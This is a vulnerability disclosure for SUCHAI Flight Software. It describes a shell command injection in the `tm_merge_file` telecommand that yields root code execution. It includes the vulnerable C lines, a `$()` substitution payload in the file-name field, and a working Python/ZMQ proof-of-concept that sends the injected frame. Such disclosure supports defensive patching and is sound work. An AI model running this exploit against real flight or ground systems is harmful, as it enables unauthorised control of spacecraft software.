### Overview

- Vendor : Universidad de Chile (SUCHAI project, SPEL lab)
- Product : suchai-flight-software (SUCHAI Flight Software)
- Version : 3.0.0.rc-2-25-g1c59222 (commit 1c59222, branch feature/framework)
- Vulnerability Class : OS Command Injection (CWE-78) leading to Remote Code Execution (RCE) as root

### Description

A vulnerability was identified in SUCHAI Flight Software v3.0.0.rc-2-25-g1c59222. The affected command is `tm_merge_file`, registered in `src/system/cmdTM.c` for the Linux build: it merges previously received file parts by assembling a shell command that concatenates a `cat` with a `find`, and inserts the attacker-supplied file name into that command string without quoting. The assembled string is handed to `system()`, so shell metacharacters embedded in the file name parameter are interpreted by the shell. The command is reachable from the remote command interface (CSP/ZMQ command port in the default deployment topology): any party that can send text commands to the spacecraft command port can supply a file name containing `$()` command substitution, and the substitution runs with the privileges of the flight software process — uid=0 (root) in the reference Linux deployment, i.e., remote code execution (RCE) as root. Semicolon-separated payloads are truncated by the communication layer (the telecommand text stops at `;`), so the `$()` form is the working injection vector.

### Vulnerability details

`src/system/cmdTM.c:50` — the command is registered with two parameters, a file name string and an id:

```c
    cmd_add("tm_merge_file", tm_merge_file, "%s %d", 2);
```

`src/system/cmdTM.c:818-820` — the file name is inserted into the shell command unquoted (`recv_files/%s`), and the assembled string is handed to `system()` unconditionally:

```c
    // Merge with cat and find shell commands
    snprintf(cmd, SCH_CMD_MAX_STR_PARAMS-1, "cat $(find -name \"%d_*.part\" | sort -V) > recv_files/%s", file_id, file_name);
    LOGI(tag, "%s", cmd);
    rc = system(cmd);
```

The `system(cmd)` call is outside any conditional block guarding the merge operation: after the part-file bookkeeping (which runs only when part files exist), the `snprintf`/`system` pair runs regardless, so the injected substitution takes effect on any well-formed invocation. A file name of `x$(id>/tmp/pwned_tm2)` turns the assembled command into `cat $(find -name "1_*.part" | sort -V) > recv_files/x$(id>/tmp/pwned_tm2)`, and the shell performs the substitution `id>/tmp/pwned_tm2` before the redirection — writing the identity of the flight software process to the file.

### PoC

Prerequisites: the reference deployment is running (suchai-app with the zmqhub topology; the command PUB socket connects to `tcp://127.0.0.1:8002`); the flight-software process runs as root in the reference Linux deployment. The script below sends a single `tm_merge_file` command with a `$()` payload in the file name; the side-effect file `/tmp/pwned_tm2` is the verdict.

```bash
#!/bin/bash
# repro_tm_merge_injection.sh — tm_merge_file command injection reproduction (SUCHAI, CWE-78).
# Sends one tm_merge_file frame with a $() command-substitution payload in file_name.
# The script only sends; observe the target console and /tmp/pwned_tm2 separately.
# Usage: bash repro_tm_merge_injection.sh   (suchai-app + zmqhub running; command PUB on 8002)
set -u

python3 - <<'PYEOF'
import time, zmq
ctx = zmq.Context()
pub = ctx.socket(zmq.PUB); pub.connect("tcp://127.0.0.1:8002")
time.sleep(4)
def send(text, dport=10):
    fmt = "{:02b}{:05b}{:05b}{:06b}{:06b}00000000".format(2, 9, 1, dport, 54)
    o = [fmt[i:i+8] for i in range(0,32,8)][::-1]
    pub.send(bytes([1]) + bytes(int(x,2) for x in o) + text.encode())
send("tm_merge_file x$(id>/tmp/pwned_tm2) 1")
time.sleep(1)
print("[SENT] tm_merge_file x$(id>/tmp/pwned_tm2) 1")
pub.close(linger=0); ctx.term()
PYEOF
```

Run with `bash repro_tm_merge_injection.sh` (suchai-app and zmqhub must be running). The command substitution in the redirection target is expanded before the redirection is opened, so `/tmp/pwned_tm2` is written even if the `recv_files` directory does not exist.

Verdict: the injected command runs with the privileges of the flight-software process (root); the screenshot below shows the result.

### Observation

![1796476606640](image/tm_merge_file/1796476606640.png)

The screenshot shows the target console echoing and dispatching the injected command, and the resulting `uid=0(root)` output of the side-effect file: the injection is remote code execution (RCE) as root.

### References

- https://gitlab.com/spel-uchile/suchai-flight-software
